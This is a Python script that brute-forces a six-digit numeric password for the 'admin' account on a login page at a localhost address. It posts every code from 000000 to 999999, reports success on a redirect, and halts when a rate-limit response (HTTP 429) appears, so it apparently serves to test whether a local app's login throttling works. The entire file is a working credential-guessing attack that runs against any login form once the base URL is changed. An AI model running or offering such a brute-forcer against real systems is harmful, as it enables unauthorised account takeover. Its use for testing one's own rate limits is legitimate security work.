import requests
import sys
import time

BASE_URL = "http://127.0.0.1:5000"
TARGET_USER = "admin"

print(f"[*] Target: {BASE_URL}/login")
print(f"[*] User: {TARGET_USER}")
print("[*] Starting 6-digit brute-force (000000 - 999999)...\n")

counter = 0
start_time = time.time()
found = False

for i in range(1000000):
    password = f"{i:06d}"
    counter += 1
    
    try:
        response = requests.post(
            f"{BASE_URL}/login",
            data={"username": TARGET_USER, "password": password},
            allow_redirects=False,
            timeout=5
        )
        
        if response.status_code == 429:
            print(f"\n\n[!] BLOCKED! Rate Limit triggered.")
            print(f"[!] Status: 429 Too Many Requests")
            print(f"[!] Attempts before block: {counter}")
            break
            
        sys.stdout.write(f"\rTrying: {password} | Checked: {counter}")
        sys.stdout.flush()

        if response.status_code == 302:
            print(f"\n\n[+] SUCCESS! Password found: {password}")
            found = True
            break
            
    except Exception as e:
        print(f"\n[!] Error on attempt {i}: {e}")
        continue

elapsed = time.time() - start_time

if found:
    print(f"[*] Time: {elapsed:.2f} sec")
elif counter > 0 and not found:
    print(f"\n[-] Script stopped. Total attempts: {counter}")